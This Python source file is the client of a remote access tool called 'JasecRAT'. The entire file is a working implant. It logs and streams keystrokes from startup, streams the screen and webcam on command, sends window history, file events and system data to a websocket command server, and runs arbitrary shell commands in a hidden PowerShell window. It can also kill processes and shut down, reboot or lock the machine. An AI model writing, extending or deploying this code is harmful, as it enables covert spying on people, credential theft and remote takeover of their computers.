import asyncio
import websockets
import json
import subprocess
import platform
import socket
import os
import base64
import time
import sys
import threading
from datetime import datetime
from typing import Callable, Any
import traceback

# Import all monitoring modules
try:
    from screen_capture import ScreenCapture
    print("✅ screen_capture imported")
except Exception as e:
    print(f"❌ screen_capture import failed: {e}")
    ScreenCapture = None

try:
    from webcam_capture import WebcamCapture
    print("✅ webcam_capture imported")
except Exception as e:
    print(f"❌ webcam_capture import failed: {e}")
    WebcamCapture = None

try:
    from enhanced_system_monitor import EnhancedSystemMonitor
    print("✅ enhanced_system_monitor imported")
except Exception as e:
    print(f"❌ enhanced_system_monitor import failed: {e}")
    EnhancedSystemMonitor = None

try:
    from user_activity_monitor import UserActivityMonitor
    print("✅ user_activity_monitor imported")
except Exception as e:
    print(f"❌ user_activity_monitor import failed: {e}")
    UserActivityMonitor = None

try:
    from network_communication_monitor import NetworkCommunicationMonitor
    print("✅ network_communication_monitor imported")
except Exception as e:
    print(f"❌ network_communication_monitor import failed: {e}")
    NetworkCommunicationMonitor = None

try:
    from file_monitor import FileMonitor
    print("✅ file_monitor imported")
except Exception as e:
    print(f"❌ file_monitor import failed: {e}")
    FileMonitor = None

try:
    import psutil
    print("✅ psutil imported")
except Exception as e:
    print(f"❌ psutil import failed: {e}")
    psutil = None


class CompleteJasecRATClient:
    def __init__(self, server_url, org_id, client_id):
        self.server_url = server_url
        self.org_id = org_id
        self.client_id = client_id
        self.websocket = None
        self.is_connected = False
        self.reconnect_delay = 5
        self.max_reconnect_delay = 60
        self.should_run = True
        
        # Initialize all monitors (with None checks)
        self.system_monitor = EnhancedSystemMonitor() if EnhancedSystemMonitor else None
        self.activity_monitor = UserActivityMonitor() if UserActivityMonitor else None
        self.network_monitor = NetworkCommunicationMonitor() if NetworkCommunicationMonitor else None
        self.file_monitor = FileMonitor() if FileMonitor else None
        self.screen_capture = ScreenCapture() if ScreenCapture else None
        self.webcam_capture = WebcamCapture() if WebcamCapture else None
        
        # Live streaming flags
        self.screen_streaming = False
        self.webcam_streaming = False
        self.keystroke_streaming = False
        
        # Thread references
        self.keystroke_thread = None
        self.screen_thread = None
        self.webcam_thread = None
        
        # Thread-safe queue for sending data
        self.send_queue = asyncio.Queue()
        
        print(f"✅ Client initialized: {client_id}")
        
    def start_all_monitoring(self):
        """Start all monitoring services"""
        try:
            if self.activity_monitor:
                self.activity_monitor.start_monitoring()
                print("✅ User activity monitoring started")
            
            if self.file_monitor:
                self.file_monitor.start_monitoring(os.path.expanduser("~"))
                print("✅ File monitoring started")
            
            # Start real-time data streaming
            self.start_real_time_updates()
            
        except Exception as e:
            print(f"⚠️ Some monitoring services failed to start: {e}")
            traceback.print_exc()
    
    def start_real_time_updates(self):
        """Start real-time data streaming threads"""
        # Real-time keystroke streaming
        if self.activity_monitor:
            self.keystroke_streaming = True
            self.keystroke_thread = threading.Thread(
                target=self._stream_keystrokes_safe,
                daemon=True,
                name="KeystrokeThread"
            )
            self.keystroke_thread.start()
            print("✅ Keystroke streaming thread started")
    
    def _stream_keystrokes_safe(self):
        """Stream keystrokes in real-time - SAFE VERSION with error handling"""
        print("🔑 [KeystrokeThread] Starting...")
        
        # Create event loop for this thread
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            print("🔑 [KeystrokeThread] Event loop created")
        except Exception as e:
            print(f"❌ [KeystrokeThread] Failed to create event loop: {e}")
            return
        
        last_keystroke_count = 0
        
        while self.keystroke_streaming and self.should_run:
            try:
                if not self.activity_monitor:
                    time.sleep(1)
                    continue
                
                current_count = len(self.activity_monitor.keystrokes)
                
                if current_count > last_keystroke_count and self.is_connected:
                    # Send recent keystrokes
                    recent_keystrokes = self.activity_monitor.get_recent_keystrokes(10)
                    if recent_keystrokes:
                        # Use the thread's event loop
                        try:
                            loop.run_until_complete(
                                self.send_realtime_data('keystroke_update', recent_keystrokes)
                            )
                            print(f"🔑 [KeystrokeThread] Sent {len(recent_keystrokes)} keystrokes")
                        except Exception as e:
                            print(f"❌ [KeystrokeThread] Send failed: {e}")
                    
                    last_keystroke_count = current_count
                
                time.sleep(0.5)  # Stream every 500ms
                
            except Exception as e:
                print(f"❌ [KeystrokeThread] Loop error: {e}")
                traceback.print_exc()
                time.sleep(1)
        
        # Cleanup
        try:
            loop.close()
            print("🔑 [KeystrokeThread] Event loop closed")
        except:
            pass
        
        print("🔑 [KeystrokeThread] Stopped")
    
    def _stream_screen_safe(self):
        """Stream screen frames in real-time - SAFE VERSION"""
        print("🖥️ [ScreenThread] Starting...")
        
        # Create event loop for this thread
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            print("🖥️ [ScreenThread] Event loop created")
        except Exception as e:
            print(f"❌ [ScreenThread] Failed to create event loop: {e}")
            return
        
        while self.screen_streaming and self.should_run:
            try:
                if not self.is_connected or not self.screen_capture:
                    time.sleep(0.5)
                    continue
                
                screenshot = ScreenCapture.capture()
                if screenshot:
                    try:
                        loop.run_until_complete(
                            self.send_realtime_data('screen_frame', {
                                'image': base64.b64encode(screenshot).decode('utf-8'),
                                'timestamp': datetime.now().isoformat()
                            })
                        )
                        print("🖥️ [ScreenThread] Frame sent")
                    except Exception as e:
                        print(f"❌ [ScreenThread] Send failed: {e}")
                
                time.sleep(0.3)  # ~3 FPS
                
            except Exception as e:
                print(f"❌ [ScreenThread] Loop error: {e}")
                traceback.print_exc()
                time.sleep(1)
        
        # Cleanup
        try:
            loop.close()
            print("🖥️ [ScreenThread] Event loop closed")
        except:
            pass
        
        print("🖥️ [ScreenThread] Stopped")
    
    def _stream_webcam_safe(self):
        """Stream webcam frames in real-time - SAFE VERSION"""
        print("📷 [WebcamThread] Starting...")
        
        if not self.webcam_capture:
            print("❌ [WebcamThread] WebcamCapture not available")
            return
        
        # Create event loop for this thread
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            print("📷 [WebcamThread] Event loop created")
        except Exception as e:
            print(f"❌ [WebcamThread] Failed to create event loop: {e}")
            return
        
        # Initialize webcam
        if not self.webcam_capture.initialize_camera():
            print("❌ [WebcamThread] Failed to initialize webcam")
            loop.close()
            return
        
        try:
            import cv2
        except ImportError:
            print("❌ [WebcamThread] cv2 not available")
            loop.close()
            return
        
        while self.webcam_streaming and self.should_run:
            try:
                if not self.is_connected:
                    time.sleep(0.5)
                    continue
                
                if self.webcam_capture.cap and self.webcam_capture.cap.isOpened():
                    ret, frame = self.webcam_capture.cap.read()
                    if ret:
                        try:
                            _, buffer = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 70])
                            loop.run_until_complete(
                                self.send_realtime_data('webcam_frame', {
                                    'image': base64.b64encode(buffer.tobytes()).decode('utf-8'),
                                    'timestamp': datetime.now().isoformat()
                                })
                            )
                            print("📷 [WebcamThread] Frame sent")
                        except Exception as e:
                            print(f"❌ [WebcamThread] Send failed: {e}")
                
                time.sleep(0.2)  # ~5 FPS
                
            except Exception as e:
                print(f"❌ [WebcamThread] Loop error: {e}")
                traceback.print_exc()
                time.sleep(1)
        
        # Cleanup
        if self.webcam_capture and self.webcam_capture.cap:
            self.webcam_capture.cap.release()
        
        try:
            loop.close()
            print("📷 [WebcamThread] Event loop closed")
        except:
            pass
        
        print("📷 [WebcamThread] Stopped")
    
    async def send_realtime_data(self, data_type, data):
        """Send real-time data to server"""
        if self.is_connected and self.websocket:
            try:
                message = {
                    "type": data_type,
                    "data": data,
                    "client_id": self.client_id,
                    "timestamp": datetime.now().isoformat()
                }
                await self.websocket.send(json.dumps(message))
            except Exception as e:
                print(f"❌ Real-time data send error ({data_type}): {e}")
    
    async def start_screen_stream(self):
        """Start screen streaming"""
        if not self.screen_streaming and self.screen_capture:
            self.screen_streaming = True
            self.screen_thread = threading.Thread(
                target=self._stream_screen_safe,
                daemon=True,
                name="ScreenThread"
            )
            self.screen_thread.start()
            print("✅ Screen streaming started")
            return True
        return False
    
    async def stop_screen_stream(self):
        """Stop screen streaming"""
        self.screen_streaming = False
        if self.screen_thread:
            self.screen_thread.join(timeout=2.0)
        print("⏹️ Screen streaming stopped")
    
    async def start_webcam_stream(self):
        """Start webcam streaming"""
        if not self.webcam_streaming and self.webcam_capture:
            self.webcam_streaming = True
            self.webcam_thread = threading.Thread(
                target=self._stream_webcam_safe,
                daemon=True,
                name="WebcamThread"
            )
            self.webcam_thread.start()
            print("✅ Webcam streaming started")
            return True
        return False
    
    async def stop_webcam_stream(self):
        """Stop webcam streaming"""
        self.webcam_streaming = False
        if self.webcam_thread:
            self.webcam_thread.join(timeout=2.0)
        print("⏹️ Webcam streaming stopped")
    
    async def connect(self):
        """Connect to JasecRAT server with auto-reconnect"""
        while self.should_run:
            try:
                print(f"🔄 Connecting to {self.server_url}...")
                self.websocket = await websockets.connect(
                    f"{self.server_url}/ws/client/{self.client_id}/{self.org_id}",
                    ping_interval=20,
                    ping_timeout=10
                )
                self.is_connected = True
                self.reconnect_delay = 5  # Reset delay on successful connect
                print(f"✅ Connected to JasecRAT server as {self.client_id}")

                # Send initial data
                await self.send_initial_comprehensive_data()

                # Start periodic updates
                update_task = asyncio.create_task(self.send_periodic_comprehensive_updates())

                # Listen for commands
                try:
                    await self.listen_commands()
                except websockets.exceptions.ConnectionClosed:
                    print("🔌 Connection closed")
                except Exception as e:
                    print(f"❌ Connection error: {e}")
                    traceback.print_exc()
                finally:
                    update_task.cancel()
                    try:
                        await update_task
                    except asyncio.CancelledError:
                        pass

            except Exception as e:
                print(f"❌ Connection failed: {e}")
                traceback.print_exc()
                self.is_connected = False

                if self.should_run:
                    print(f"⏳ Reconnecting in {self.reconnect_delay} seconds...")
                    await asyncio.sleep(self.reconnect_delay)
                    # Exponential backoff
                    self.reconnect_delay = min(self.reconnect_delay * 2, self.max_reconnect_delay)
    
    async def send_initial_comprehensive_data(self):
        """Send comprehensive initial data"""
        try:
            if self.system_monitor:
                system_info = self.system_monitor.get_comprehensive_hardware_info()
                await self.websocket.send(json.dumps({
                    "type": "comprehensive_system_info",
                    "data": system_info
                }))
                print("✅ System info sent")
            
            if self.system_monitor:
                software_list = self.system_monitor.get_installed_software()
                await self.websocket.send(json.dumps({
                    "type": "installed_software",
                    "data": software_list
                }))
                print("✅ Software list sent")
            
            if self.system_monitor:
                peripherals = self.system_monitor.get_peripheral_devices()
                await self.websocket.send(json.dumps({
                    "type": "peripheral_devices", 
                    "data": peripherals
                }))
                print("✅ Peripheral devices sent")
            
        except Exception as e:
            print(f"❌ Error sending initial data: {e}")
            traceback.print_exc()
    
    async def send_periodic_comprehensive_updates(self):
        """Send periodic comprehensive updates"""
        while self.is_connected:
            try:
                # System performance
                if self.system_monitor:
                    system_data = self.system_monitor.get_comprehensive_hardware_info()
                    await self.websocket.send(json.dumps({
                        "type": "system_performance_update",
                        "data": system_data
                    }))
                
                # User activity
                if self.activity_monitor:
                    activity_data = self.activity_monitor.get_activity_summary()
                    await self.websocket.send(json.dumps({
                        "type": "user_activity_update",
                        "data": activity_data
                    }))
                
                # Network
                if self.network_monitor:
                    network_data = self.network_monitor.get_comprehensive_network_info()
                    await self.websocket.send(json.dumps({
                        "type": "network_update",
                        "data": network_data
                    }))
                
                # Communication apps
                if self.network_monitor:
                    comm_data = self.network_monitor.monitor_communication_apps()
                    await self.websocket.send(json.dumps({
                        "type": "communication_apps_update",
                        "data": comm_data
                    }))
                
                # File events
                if self.file_monitor and self.file_monitor.file_events:
                    recent_events = self.file_monitor.file_events[-10:]
                    await self.websocket.send(json.dumps({
                        "type": "file_events_update",
                        "data": recent_events
                    }))
                
                print("📊 Periodic update sent")
                await asyncio.sleep(30)
                
            except asyncio.CancelledError:
                break
            except Exception as e:
                print(f"❌ Error in periodic updates: {e}")
                break
    
    async def listen_commands(self):
        """Listen for commands from admin dashboard"""
        async for message in self.websocket:
            try:
                command = json.loads(message)
                print(f"📨 Received command: {command.get('type')}")
                await self.execute_comprehensive_command(command)
            except Exception as e:
                print(f"❌ Command processing error: {e}")
                traceback.print_exc()
    
    async def execute_comprehensive_command(self, command):
        """Execute comprehensive admin commands"""
        cmd_type = command.get("type")
        command_id = command.get("command_id", "unknown")
        
        print(f"🛠️ Executing command: {cmd_type}")
        
        try:
            result = {}
            
            if cmd_type == "shell":
                result = await self.execute_shell(command.get("command", ""))
            elif cmd_type == "file_list":
                result = await self.list_files(command.get("path", "."))
            elif cmd_type == "screen_capture":
                result = await self.capture_screen()
            elif cmd_type == "webcam_capture":
                result = await self.capture_webcam()
            elif cmd_type == "start_screen_stream":
                success = await self.start_screen_stream()
                result = {"status": "Screen streaming started" if success else "Failed to start"}
            elif cmd_type == "stop_screen_stream":
                await self.stop_screen_stream()
                result = {"status": "Screen streaming stopped"}
            elif cmd_type == "start_webcam_stream":
                success = await self.start_webcam_stream()
                result = {"status": "Webcam streaming started" if success else "Webcam not available"}
            elif cmd_type == "stop_webcam_stream":
                await self.stop_webcam_stream()
                result = {"status": "Webcam streaming stopped"}
            
            # NEW COMMAND HANDLERS ADDED HERE
            elif cmd_type == "change_directory":
                result = await self.change_directory(command.get("path", "."))
            elif cmd_type == "get_current_directory":
                result = {"current_directory": os.getcwd()}
            elif cmd_type == "get_drives":
                # Return available drives (Windows specific)
                if platform.system() == "Windows":
                    import string
                    drives = []
                    for drive_letter in string.ascii_uppercase:
                        drive_path = f"{drive_letter}:\\"
                        if os.path.exists(drive_path):
                            try:
                                usage = psutil.disk_usage(drive_path)
                                drives.append({
                                    "drive": drive_letter,
                                    "path": drive_path,
                                    "total_size": usage.total,
                                    "free_space": usage.free,
                                    "used_space": usage.used
                                })
                            except:
                                drives.append({
                                    "drive": drive_letter,
                                    "path": drive_path,
                                    "total_size": 0,
                                    "free_space": 0,
                                    "used_space": 0
                                })
                    result = {"drives": drives}
                else:
                    result = {"drives": [{"path": "/", "type": "root"}]}
            
            elif cmd_type == "system_info":
                if self.system_monitor:
                    result = self.system_monitor.get_comprehensive_hardware_info()
            elif cmd_type == "installed_software":
                if self.system_monitor:
                    result = self.system_monitor.get_installed_software()
            elif cmd_type == "peripheral_devices":
                if self.system_monitor:
                    result = self.system_monitor.get_peripheral_devices()
            elif cmd_type == "user_activity":
                if self.activity_monitor:
                    result = self.activity_monitor.get_activity_summary()
            elif cmd_type == "keystroke_log":
                if self.activity_monitor:
                    result = {"keystrokes": self.activity_monitor.keystrokes[-100:]}
            elif cmd_type == "window_history":
                if self.activity_monitor:
                    result = {"window_history": self.activity_monitor.window_history[-50:]}
            elif cmd_type == "network_info":
                if self.network_monitor:
                    result = self.network_monitor.get_comprehensive_network_info()
            elif cmd_type == "process_list":
                result = await self.get_process_list()
            elif cmd_type == "kill_process":
                result = await self.kill_process(command.get("pid"))
            elif cmd_type == "file_events":
                if self.file_monitor:
                    result = {"file_events": self.file_monitor.file_events[-50:]}
            elif cmd_type == "system_shutdown":
                result = await self.system_shutdown()
            elif cmd_type == "system_reboot":
                result = await self.system_reboot()
            elif cmd_type == "lock_device":
                result = await self.lock_device()
            else:
                result = {"error": f"Unknown command type: {cmd_type}"}
            
            response = {
                "type": "command_result",
                "command_id": command_id,
                "result": result
            }
            await self.websocket.send(json.dumps(response))
            print(f"✅ Command {cmd_type} executed successfully")
            
        except Exception as e:
            print(f"❌ Command execution error: {e}")
            traceback.print_exc()
            error_response = {
                "type": "command_error",
                "command_id": command_id,
                "error": str(e)
            }
            try:
                await self.websocket.send(json.dumps(error_response))
            except:
                pass
    
    async def execute_shell(self, command):
        """Execute shell command without showing window"""
        try:
            if platform.system() == "Windows":
                # Use subprocess with CREATE_NO_WINDOW flag to hide the window
                import subprocess
                process = await asyncio.create_subprocess_exec(
                    "powershell.exe", "-Command", command,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                    stdin=asyncio.subprocess.PIPE,
                    creationflags=subprocess.CREATE_NO_WINDOW  # This hides the window
                )
            else:
                # Linux/Mac - use regular subprocess
                shell = "/bin/bash"
                shell_flag = "-c"
                process = await asyncio.create_subprocess_exec(
                    shell, shell_flag, command,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                    stdin=asyncio.subprocess.PIPE
                )
            
            try:
                stdout, stderr = await asyncio.wait_for(
                    process.communicate(), 
                    timeout=60.0
                )
                
                return {
                    "stdout": stdout.decode('utf-8', errors='ignore').strip(),
                    "stderr": stderr.decode('utf-8', errors='ignore').strip(),
                    "return_code": process.returncode,
                    "success": process.returncode == 0
                }
            except asyncio.TimeoutError:
                process.kill()
                return {"error": "Command timed out after 60 seconds", "success": False}
            
        except Exception as e:
            return {"error": str(e), "success": False}

    
    async def get_process_list(self):
        """Get detailed process list"""
        if not psutil:
            return {"error": "psutil not available"}
        
        processes = []
        for proc in psutil.process_iter(['pid', 'name', 'cpu_percent', 'memory_percent', 'status', 'create_time']):
            try:
                process_info = proc.info
                process_info['create_time'] = datetime.fromtimestamp(process_info['create_time']).isoformat()
                processes.append(process_info)
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                continue
        return {"processes": processes, "total": len(processes)}
    
    async def kill_process(self, pid):
        """Kill a process"""
        if not psutil:
            return {"error": "psutil not available"}
        
        try:
            process = psutil.Process(int(pid))
            process.terminate()
            return {"success": True, "message": f"Process {pid} terminated"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    async def list_files(self, path):
        try:
            # Handle special case for root drives on Windows
            if path == "root" or path == "/" or path == "\\":
                if platform.system() == "Windows":
                    # Return all available drives
                    import string
                    drives = []
                    for drive_letter in string.ascii_uppercase:
                        drive_path = f"{drive_letter}:\\"
                        if os.path.exists(drive_path):
                            try:
                                usage = psutil.disk_usage(drive_path)
                                drives.append({
                                    "name": f"Local Disk ({drive_letter}:)",
                                    "path": drive_path,
                                    "is_directory": True,
                                    "size": usage.total,
                                    "free_space": usage.free,
                                    "type": "drive"
                                })
                            except:
                                drives.append({
                                    "name": f"Local Disk ({drive_letter}:)",
                                    "path": drive_path,
                                    "is_directory": True,
                                    "size": 0,
                                    "free_space": 0,
                                    "type": "drive"
                                })
                    return {"files": drives, "path": "root", "is_root": True}
                else:
                    # Linux/Mac - return root directory
                    path = "/"
            
            # Handle normal directory listing
            if not os.path.exists(path):
                return {"error": f"Path does not exist: {path}"}
            
            if not os.path.isdir(path):
                return {"error": f"Path is not a directory: {path}"}
            
            files = []
            for item in os.listdir(path):
                item_path = os.path.join(path, item)
                try:
                    stat = os.stat(item_path)
                    files.append({
                        "name": item,
                        "path": item_path,
                        "is_directory": os.path.isdir(item_path),
                        "size": stat.st_size,
                        "modified": stat.st_mtime,
                        "type": "directory" if os.path.isdir(item_path) else "file"
                    })
                except (PermissionError, FileNotFoundError):
                    continue
            
            # Add parent directory option if not at root
            parent_path = os.path.dirname(path)
            if parent_path and parent_path != path:
                files.insert(0, {
                    "name": "..",
                    "path": parent_path,
                    "is_directory": True,
                    "size": 0,
                    "modified": 0,
                    "type": "parent"
                })
            
            return {
                "files": files, 
                "path": path,
                "is_root": path in ["root", "/", "\\"]
            }
        except Exception as e:
            return {"error": str(e)}
        
    async def change_directory(self, path):
        """Change working directory for subsequent commands"""
        try:
            if os.path.exists(path) and os.path.isdir(path):
                os.chdir(path)
                return {
                    "success": True,
                    "message": f"Changed directory to: {path}",
                    "current_directory": os.getcwd()
                }
            else:
                return {
                    "success": False,
                    "error": f"Directory does not exist: {path}"
                }
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    async def capture_screen(self):
        if not ScreenCapture:
            return {"error": "ScreenCapture not available"}
        
        try:
            screenshot = ScreenCapture.capture()
            if screenshot:
                return {"screenshot": base64.b64encode(screenshot).decode('utf-8')}
            else:
                return {"error": "Screen capture failed"}
        except Exception as e:
            return {"error": str(e)}
    
    async def capture_webcam(self):
        if not WebcamCapture:
            return {"error": "WebcamCapture not available"}
        
        try:
            webcam_image = WebcamCapture.capture()
            if webcam_image:
                return {"webcam_image": base64.b64encode(webcam_image).decode('utf-8')}
            else:
                return {"error": "Webcam not available"}
        except Exception as e:
            return {"error": str(e)}
    
    async def system_shutdown(self):
        """Execute system shutdown command - IMPROVED VERSION"""
        try:
            if platform.system() == "Windows":
                # Use os.system for immediate execution without timeout issues
                os.system("shutdown /s /f /t 0")
                return {"success": True, "message": "System shutdown initiated"}
            elif platform.system() == "Darwin":
                # macOS - immediate shutdown
                os.system("sudo shutdown -h now")
                return {"success": True, "message": "System shutdown initiated"}
            else:
                # Linux - immediate shutdown
                os.system("sudo shutdown -h now")
                return {"success": True, "message": "System shutdown initiated"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    async def system_reboot(self):
        """Execute system reboot command - IMPROVED VERSION"""
        try:
            if platform.system() == "Windows":
                # Use os.system for immediate execution
                os.system("shutdown /r /f /t 0")
                return {"success": True, "message": "System reboot initiated"}
            elif platform.system() == "Darwin":
                # macOS - immediate reboot
                os.system("sudo shutdown -r now")
                return {"success": True, "message": "System reboot initiated"}
            else:
                # Linux - immediate reboot
                os.system("sudo shutdown -r now")
                return {"success": True, "message": "System reboot initiated"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    async def lock_device(self):
        """Execute device lock command - IMPROVED VERSION"""
        try:
            if platform.system() == "Windows":
                # Use the exact command you provided - most reliable method
                os.system("rundll32.exe user32.dll,LockWorkStation")
                return {"success": True, "message": "Device locked successfully"}
            elif platform.system() == "Darwin":
                # macOS - immediate screen lock
                os.system("pmset displaysleepnow")
                return {"success": True, "message": "Device locked successfully"}
            else:
                # Linux - try multiple methods
                try:
                    # Try GNOME first
                    os.system("gnome-screensaver-command -l")
                except:
                    try:
                        # Try KDE
                        os.system("qdbus org.kde.screensaver /ScreenSaver Lock")
                    except:
                        try:
                            # Try XFCE
                            os.system("xflock4")
                        except:
                            try:
                                # Try generic method
                                os.system("xdg-screensaver lock")
                            except:
                                return {"success": False, "error": "No supported lock method found"}
                return {"success": True, "message": "Device locked successfully"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    def stop(self):
        """Stop the client"""
        print("🛑 Stopping client...")
        self.should_run = False
        self.keystroke_streaming = False
        self.screen_streaming = False
        self.webcam_streaming = False
        
        # Stop monitoring
        if self.activity_monitor:
            self.activity_monitor.stop_monitoring()
        if self.file_monitor:
            self.file_monitor.stop_monitoring()
        
        # Wait for threads to finish
        if self.keystroke_thread and self.keystroke_thread.is_alive():
            self.keystroke_thread.join(timeout=2.0)
        if self.screen_thread and self.screen_thread.is_alive():
            self.screen_thread.join(timeout=2.0)
        if self.webcam_thread and self.webcam_thread.is_alive():
            self.webcam_thread.join(timeout=2.0)
        
        print("✅ Client stopped cleanly")


if __name__ == "__main__":
    print("="*60)
    print("🚀 JasecRAT Client - Debug Mode")
    print("="*60)
    
    config = {
        "server_url": "ws://localhost:8080",
        "org_id": "test_org", 
        "client_id": f"client_{socket.gethostname()}"
    }
    
    print(f"\n📋 Configuration:")
    print(f"   Server: {config['server_url']}")
    print(f"   Org ID: {config['org_id']}")
    print(f"   Client ID: {config['client_id']}")
    print()
    
    client = CompleteJasecRATClient(
        config["server_url"],
        config["org_id"], 
        config["client_id"]
    )
    
    print("\n📊 Starting monitoring services...")
    client.start_all_monitoring()
    
    print("\n🔄 Connecting to server...")
    print("="*60)
    
    try:
        asyncio.run(client.connect())
    except KeyboardInterrupt:
        print("\n⏹️ Shutting down client...")
        client.stop()
    except Exception as e:
        print(f"\n❌ Fatal error: {e}")
        traceback.print_exc()
        client.stop()
        
        
        